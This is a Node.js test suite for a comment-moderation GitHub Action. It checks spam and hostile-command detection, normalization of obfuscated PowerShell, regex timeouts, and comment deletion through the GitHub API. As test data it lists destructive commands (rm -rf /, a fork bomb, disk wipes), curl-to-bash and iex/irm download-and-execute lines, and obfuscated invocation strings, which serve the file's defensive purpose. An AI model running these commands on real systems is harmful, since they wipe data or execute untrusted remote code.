'use strict';

const assert = require('assert');

// Use the runner's global `test` (Jest and similar) or fall back to Node's built-in runner.
const test = typeof globalThis.test === 'function' ? globalThis.test : require('node:test');
const fs = require('fs');
const os = require('os');
const path = require('path');

const {
  analyzeComment,
  analyzeCommentWithTimeout,
  apiRoot,
  compileRules,
  isTrustedAuthor,
  main,
  normalizeSeverity,
  parseAssociations,
  parseCustomRules,
  parseScanTimeout,
  scanText,
  shouldFlag
} = require('../src/index.js');
const { normalizeText } = require('../src/normalize.js');

// Runs main() against a fake event. Nothing global is touched (env, fetch and
// logging are all passed in), so tests are safe under any runner, even one that
// starts async tests without waiting for the previous one.
async function runAction({ env = {}, event, response } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'comment-guard-'));
  const eventPath = path.join(dir, 'event.json');
  const outputPath = path.join(dir, 'output.txt');
  fs.writeFileSync(eventPath, JSON.stringify(event));
  fs.writeFileSync(outputPath, '');

  const calls = [];
  const fetchImpl = async (url, options) => {
    calls.push({ url, options });
    return response || { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
  };

  await main({
    env: {
      GITHUB_REPOSITORY: 'octo/repo',
      GITHUB_EVENT_NAME: 'issue_comment',
      GITHUB_EVENT_PATH: eventPath,
      GITHUB_OUTPUT: outputPath,
      ...env
    },
    fetchImpl,
    log: () => {}
  });

  const outputs = {};
  for (const line of fs.readFileSync(outputPath, 'utf8').split(/\r?\n/)) {
    const at = line.indexOf('=');
    if (at > 0) outputs[line.slice(0, at)] = line.slice(at + 1);
  }
  return { calls, outputs };
}

function commentEvent(body, extra = {}, eventAction = 'created') {
  return {
    action: eventAction,
    comment: { id: 123, body, user: { login: 'someone' }, author_association: 'NONE', ...extra }
  };
}

test('severity normalization uses a safe default', () => {
  assert.strictEqual(normalizeSeverity('HIGH'), 'high');
  assert.strictEqual(normalizeSeverity('invalid'), 'medium');
});

test('custom rules accept an array or rules wrapper', () => {
  const rule = { id: 'my-rule', severity: 'high', patterns: ['custom\\s+spam'] };
  assert.strictEqual(parseCustomRules(JSON.stringify([rule])).length, 1);
  assert.strictEqual(parseCustomRules(JSON.stringify({ rules: [rule] })).length, 1);
  assert.throws(() => parseCustomRules('{invalid'), /Invalid custom rules JSON/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ patterns: ['('] }])), /invalid pattern/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ severity: 'urgent', patterns: ['spam'] }])), /invalid severity/);
});

test('compiled rules combine custom rules with the small bundled defaults', () => {
  const compiled = compileRules(parseCustomRules(JSON.stringify([
    { id: 'custom-rule', patterns: ['custom\\s+spam'] }
  ])));
  for (const id of [
    'custom-rule',
    'obvious-promotion-spam',
    'malicious-commands',
    'suspicious-windows-commands',
    'download-and-execute',
    'obfuscated-execution',
    'string-building-near-execution',
    'string-obfuscation-primitives'
  ]) {
    assert.ok(compiled.some((rule) => rule.id === id), `missing rule ${id}`);
  }
  assert.ok(compiled.length <= 10);
});

test('analysis matches configured patterns case-insensitively', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'blocked-word', severity: 'high', patterns: ['badword'] }
  ]));
  const result = analyzeComment('This contains BADWORD.', rules);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.hits[0].rule, 'blocked-word');
  assert.strictEqual(scanText('This contains BADWORD.', rules).level, 'high');
});

test('severity threshold controls whether a comment is flagged', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'medium-rule', severity: 'medium', patterns: ['match'] }
  ]));
  const result = analyzeComment('match', rules);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
  assert.strictEqual(shouldFlag(analyzeComment('safe text', rules), 'low'), false);
});

test('built-in defaults target obvious promotion spam, not general security terms', () => {
  const rules = compileRules([]);
  assert.strictEqual(shouldFlag(analyzeComment('Buy followers today', rules), 'medium'), true);
  assert.strictEqual(shouldFlag(analyzeComment('Metasploit is used in this tutorial', rules), 'medium'), false);
});

test('destructive commands are high severity', () => {
  const rules = compileRules([]);
  for (const text of ['sudo rm -rf /', 'rm -fr /*', ':(){ :|:& };:', 'mkfs.ext4 /dev/sda1',
    'dd if=/dev/zero of=/dev/sda bs=1M', 'chmod -R 777 /']) {
    const result = analyzeComment(text, rules);
    assert.strictEqual(result.level, 'high', text);
    assert.strictEqual(shouldFlag(result, 'high'), true, text);
  }
});

test('common legitimate commands are not flagged at the default threshold', () => {
  const rules = compileRules([]);
  for (const text of [
    'rm -rf /tmp/build',
    'dd if=/dev/zero of=/dev/null bs=1M',
    'chmod 777 /var/www/uploads',
    'curl https://example.com/f | sha256sum',
    'echo abc | base64 -d | shasum',
    'curl -fsSL https://example.com/install.sh | bash',
    'irm https://get.scoop.sh | iex',
    'iex (irm get.scoop.sh)',
    'Write-Host ("Total: {0}" -f $count)',
    'Write-Host ("{0:N2} of {1}" -f $a, $b)',
    'Run `iex` in PowerShell, then `irm` the file',
    'Thanks, this fixed my build!'
  ]) {
    assert.strictEqual(shouldFlag(analyzeComment(text, rules), 'medium'), false, text);
  }
});

test('download-and-execute only triggers when the threshold is lowered to low', () => {
  const rules = compileRules([]);
  const result = analyzeComment('curl -fsSL https://example.com/install.sh | bash', rules);
  assert.strictEqual(result.level, 'low');
  assert.strictEqual(shouldFlag(result, 'low'), true);
});

test('normalizer resolves common PowerShell string tricks', () => {
  assert.strictEqual(
    normalizeText('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))'),
    'iex (irm ("sfcscan.sbs"))'
  );
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText('i`ex'), 'iex');
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
});

test('normalizer leaves ordinary text and markdown code spans alone', () => {
  for (const text of ['Run `iex` now', '"{0:N2}" -f $x', 'plain text']) {
    assert.strictEqual(normalizeText(text), text);
  }
});

test('markdown that touches letters is never mistaken for evasion', () => {
  const rules = compileRules([]);
  for (const text of ['the `foo`s are broken and `bar`z too', 'use `git`hub actions', 'Run `iex` in PowerShell']) {
    const result = analyzeComment(text, rules);
    assert.strictEqual(shouldFlag(result, 'low'), false, text);
  }
});

test('format-operator obfuscation is flagged directly', () => {
  const rules = compileRules([]);
  const result = analyzeComment('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))', rules);
  assert.strictEqual(result.level, 'high');
  assert.ok(result.hits.some((hit) => hit.rule === 'obfuscated-execution'));
  assert.strictEqual(shouldFlag(result, 'medium'), true);
});

test('a match that only appears after normalizing is reported as evasion', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));

  const backtick = analyzeComment('i`ex (irm "http://example.invalid/a")', rules);
  assert.strictEqual(backtick.level, 'high');
  assert.ok(backtick.hits.some((hit) => hit.rule === 'evasion-detected'));
});

test('execution cmdlets next to string assembly are flagged at medium', () => {
  const rules = compileRules([]);
  assert.strictEqual(shouldFlag(analyzeComment("iex ($parts -join '')", rules), 'medium'), true);
  assert.strictEqual(shouldFlag(analyzeComment('x = "{1}{0}" -f "a","b"', rules), 'medium'), true);
  assert.strictEqual(analyzeComment("$env:ComSpec[4,15,25]-join''", rules).level, 'high');
});

test('hostile 65k-character comments are scanned quickly', () => {
  const rules = compileRules([]);
  const inputs = [
    'schtasks /create /sc' + ' '.repeat(65000),
    'at 1:11' + ' '.repeat(65000),
    '"{0}{1}" -f '.repeat(5000),
    "'a'+".repeat(13000),
    'iex ' + '{0}'.repeat(20000),
    '{0} -f " '.repeat(7000)
  ];
  const start = Date.now();
  for (const text of inputs) analyzeComment(text, rules);
  assert.ok(Date.now() - start < 2000, 'scanning took too long');
});

test('api-url must be HTTPS', () => {
  assert.strictEqual(apiRoot(''), 'https://api.github.com');
  assert.strictEqual(apiRoot('https://ghe.example.com/api/v3/'), 'https://ghe.example.com/api/v3');
  assert.throws(() => apiRoot('http://ghe.example.com/api/v3'), /HTTPS/);
  assert.throws(() => apiRoot('not a url'));
});

test('trusted author associations are parsed and matched', () => {
  assert.deepStrictEqual([...parseAssociations('')].sort(), ['COLLABORATOR', 'MEMBER', 'OWNER']);
  assert.deepStrictEqual([...parseAssociations(' owner , contributor ')].sort(), ['CONTRIBUTOR', 'OWNER']);
  assert.strictEqual(parseAssociations('none').size, 0);
  const trusted = parseAssociations('');
  assert.strictEqual(isTrustedAuthor({ author_association: 'MEMBER' }, trusted), true);
  assert.strictEqual(isTrustedAuthor({ author_association: 'NONE' }, trusted), false);
  assert.strictEqual(isTrustedAuthor({ author_association: 'OWNER' }, parseAssociations('none')), false);
  assert.strictEqual(isTrustedAuthor({}, trusted), false);
});

test('flag mode reports a match without deleting', async () => {
  const { calls, outputs } = await runAction({ event: commentEvent('Buy followers today') });
  assert.strictEqual(calls.length, 0);
  assert.strictEqual(outputs.scanned, '1');
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
  assert.strictEqual(outputs.action, 'flag');
});

test('delete mode removes an issue comment with the supplied token', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 'test-token' },
    event: commentEvent('Buy followers today')
  });
  assert.strictEqual(calls.length, 1);
  assert.strictEqual(calls[0].url, 'https://api.github.com/repos/octo/repo/issues/comments/123');
  assert.strictEqual(calls[0].options.method, 'DELETE');
  assert.strictEqual(calls[0].options.headers.Authorization, 'Bearer test-token');
  assert.strictEqual(outputs.moderated, '1');
});

test('delete mode uses the review-comment route for pull request review comments', async () => {
  const { calls } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', GITHUB_EVENT_NAME: 'pull_request_review_comment' },
    event: commentEvent('Buy followers today')
  });
  assert.strictEqual(calls[0].url, 'https://api.github.com/repos/octo/repo/pulls/comments/123');
});

test('the api-url input is honoured, including hyphenated variable names', async () => {
  const { calls } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', 'INPUT_API-URL': 'https://ghe.example.com/api/v3/' },
    event: commentEvent('Buy followers today')
  });
  assert.strictEqual(calls[0].url, 'https://ghe.example.com/api/v3/repos/octo/repo/issues/comments/123');
});

test('comments below the severity threshold are left alone', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', INPUT_SEVERITY: 'high' },
    event: commentEvent('Buy followers today')
  });
  assert.strictEqual(calls.length, 0);
  assert.strictEqual(outputs.flagged, '0');
});

test('comments from owners, members and collaborators are skipped by default', async () => {
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
    const { calls, outputs } = await runAction({
      env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
      event: commentEvent('Buy followers today', { author_association: association })
    });
    assert.strictEqual(calls.length, 0, association);
    assert.strictEqual(outputs.scanned, '0', association);
  }
});

test('trusted-associations can be set to none to scan everyone', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't', 'INPUT_TRUSTED-ASSOCIATIONS': 'none' },
    event: commentEvent('Buy followers today', { author_association: 'OWNER' })
  });
  assert.strictEqual(calls.length, 1);
  assert.strictEqual(outputs.moderated, '1');
});

test('deleted-comment events are ignored', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
    event: commentEvent('Buy followers today', {}, 'deleted')
  });
  assert.strictEqual(calls.length, 0);
  assert.strictEqual(outputs.scanned, '0');
});

test('a comment that is already gone is not an error', async () => {
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
    event: commentEvent('Buy followers today'),
    response: { ok: false, status: 404, statusText: 'Not Found', text: async () => '' }
  });
  assert.strictEqual(calls.length, 1);
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
});

test('other API failures fail the run', async () => {
  await assert.rejects(
    runAction({
      env: { INPUT_ACTION: 'delete', INPUT_TOKEN: 't' },
      event: commentEvent('Buy followers today'),
      response: { ok: false, status: 403, statusText: 'Forbidden', text: async () => 'Resource not accessible' }
    }),
    /GitHub API 403/
  );
});

test('delete mode requires a token', async () => {
  await assert.rejects(
    runAction({ env: { INPUT_ACTION: 'delete' }, event: commentEvent('Buy followers today') }),
    /token/
  );
});

test('unsupported events and bad inputs are rejected', async () => {
  await assert.rejects(
    runAction({ env: { GITHUB_EVENT_NAME: 'push' }, event: commentEvent('x') }),
    /only supports/
  );
  await assert.rejects(
    runAction({ env: { INPUT_ACTION: 'purge' }, event: commentEvent('x') }),
    /Unknown action/
  );
  await assert.rejects(
    runAction({ env: { INPUT_SEVERITY: 'urgent' }, event: commentEvent('x') }),
    /Unknown severity/
  );
});

// A pattern with exponential backtracking, and a comment built to trigger it.
const SLOW_RULES = JSON.stringify([{ id: 'slow-rule', severity: 'low', patterns: ['(a+)+$'] }]);
const SLOW_COMMENT = 'a'.repeat(45) + '!';

test('scan timeout input is validated', () => {
  assert.strictEqual(parseScanTimeout(''), 2000);
  assert.strictEqual(parseScanTimeout(' 500 '), 500);
  for (const bad of ['abc', '-5', '50', '99999', '1.5', '1e3']) {
    assert.throws(() => parseScanTimeout(bad), /scan-timeout-ms/, bad);
  }
});

test('the threaded scan gives the same answer as the direct scan', async () => {
  const rules = compileRules(parseCustomRules(JSON.stringify([
    { id: 'blocked-word', severity: 'high', patterns: ['badword'] }
  ])));
  for (const text of [
    'This contains BADWORD.',
    'Buy followers today',
    "& ('i'+'ex') (irm 'http://example.invalid/a')",
    'Thanks, this fixed my build!',
    ''
  ]) {
    const threaded = await analyzeCommentWithTimeout(text, rules, 5000);
    // Compare as plain data: Jest runs tests in a sandbox whose objects have a
    // different prototype from the worker's, which deepStrictEqual would reject.
    assert.strictEqual(JSON.stringify(threaded), JSON.stringify(analyzeComment(text, rules)), text);
  }
});

test('a scan that runs too long is stopped and treated as high severity', async () => {
  const rules = compileRules(parseCustomRules(SLOW_RULES));
  const start = Date.now();
  const result = await analyzeCommentWithTimeout(SLOW_COMMENT, rules, 300);
  assert.strictEqual(result.timedOut, true);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.hits[0].rule, 'scan-timeout');
  assert.strictEqual(shouldFlag(result, 'high'), true);
  assert.ok(Date.now() - start < 3000, 'the stuck scan was not stopped promptly');
});

test('a timed-out scan is flagged and deleted in delete mode', async () => {
  const { calls, outputs } = await runAction({
    env: {
      INPUT_ACTION: 'delete',
      INPUT_TOKEN: 't',
      INPUT_RULES: SLOW_RULES,
      'INPUT_SCAN-TIMEOUT-MS': '300',
      INPUT_SEVERITY: 'high'
    },
    event: commentEvent(SLOW_COMMENT)
  });
  assert.strictEqual(calls.length, 1);
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  assert.strictEqual(outputs.level, 'high');
});

test('an invalid scan-timeout-ms fails the run', async () => {
  await assert.rejects(
    runAction({ env: { 'INPUT_SCAN-TIMEOUT-MS': 'soon' }, event: commentEvent('x') }),
    /scan-timeout-ms/
  );
});